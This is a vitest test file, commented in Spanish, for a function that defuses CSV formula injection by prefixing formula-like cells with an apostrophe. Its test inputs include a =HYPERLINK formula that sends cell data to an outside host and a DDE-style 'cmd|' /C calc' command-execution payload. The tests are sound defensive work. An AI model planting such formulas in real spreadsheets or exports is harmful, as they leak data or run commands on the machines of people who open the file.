import { describe, expect, it } from "vitest";
import { csvAmount } from "@/lib/accounting-reports-pure";
import { csvSafeText } from "@/lib/csv-pure";

/**
 * F-288 (regla S17 de docs/00): una celda de texto que empieza como una
 * fórmula sale con «'» delante para que la hoja de cálculo la abra como
 * texto; los negativos escritos como texto siguen siendo números.
 */
describe("csvSafeText", () => {
  it("antepone «'» a los seis comienzos de fórmula", () => {
    expect(csvSafeText("=SUMA(A1:A9)")).toBe("'=SUMA(A1:A9)");
    expect(csvSafeText("+A1")).toBe("'+A1");
    expect(csvSafeText("-A1")).toBe("'-A1");
    expect(csvSafeText("@SUMA(A1)")).toBe("'@SUMA(A1)");
    expect(csvSafeText("\t=A1")).toBe("'\t=A1");
    expect(csvSafeText("\r=A1")).toBe("'\r=A1");
  });

  it("también al salto de línea y a las variantes de ancho completo (OWASP)", () => {
    expect(csvSafeText("\n=A1")).toBe("'\n=A1");
    // ＝ ＋ － ＠
    for (const start of ["＝", "＋", "－", "＠"])
      expect(csvSafeText(`${start}A1`)).toBe(`'${start}A1`);
  });

  it("neutraliza =HYPERLINK, la fórmula que se lleva datos con un clic", () => {
    const link = '=HYPERLINK("https://x.test/?d="&A2;"Ver más")';
    expect(csvSafeText(link)).toBe(`'${link}`);
  });

  it("un «-» seguido de una cifra no basta para dejarlo: puede ser una fórmula", () => {
    expect(csvSafeText("-2+3+cmd|' /C calc'!A0")).toBe("'-2+3+cmd|' /C calc'!A0");
    expect(csvSafeText("-1+1")).toBe("'-1+1");
  });

  it("deja igual los negativos escritos como texto (csvAmount) y el «-» solo", () => {
    expect(csvSafeText(csvAmount(-1.5))).toBe("-1,50");
    expect(csvSafeText("-3")).toBe("-3");
    expect(csvSafeText("-0.25")).toBe("-0.25");
    expect(csvSafeText("-")).toBe("-");
  });

  it("no toca el texto común ni un «=» que no está al comienzo", () => {
    for (const text of ["", "Ana Pérez", "1,50", "2026-10-29", "a=b", "x;=1"])
      expect(csvSafeText(text)).toBe(text);
  });

  it("con «;» y «=» a la vez, el «'» va dentro del texto (las comillas, después)", () => {
    expect(csvSafeText("=1;2")).toBe("'=1;2");
  });
});
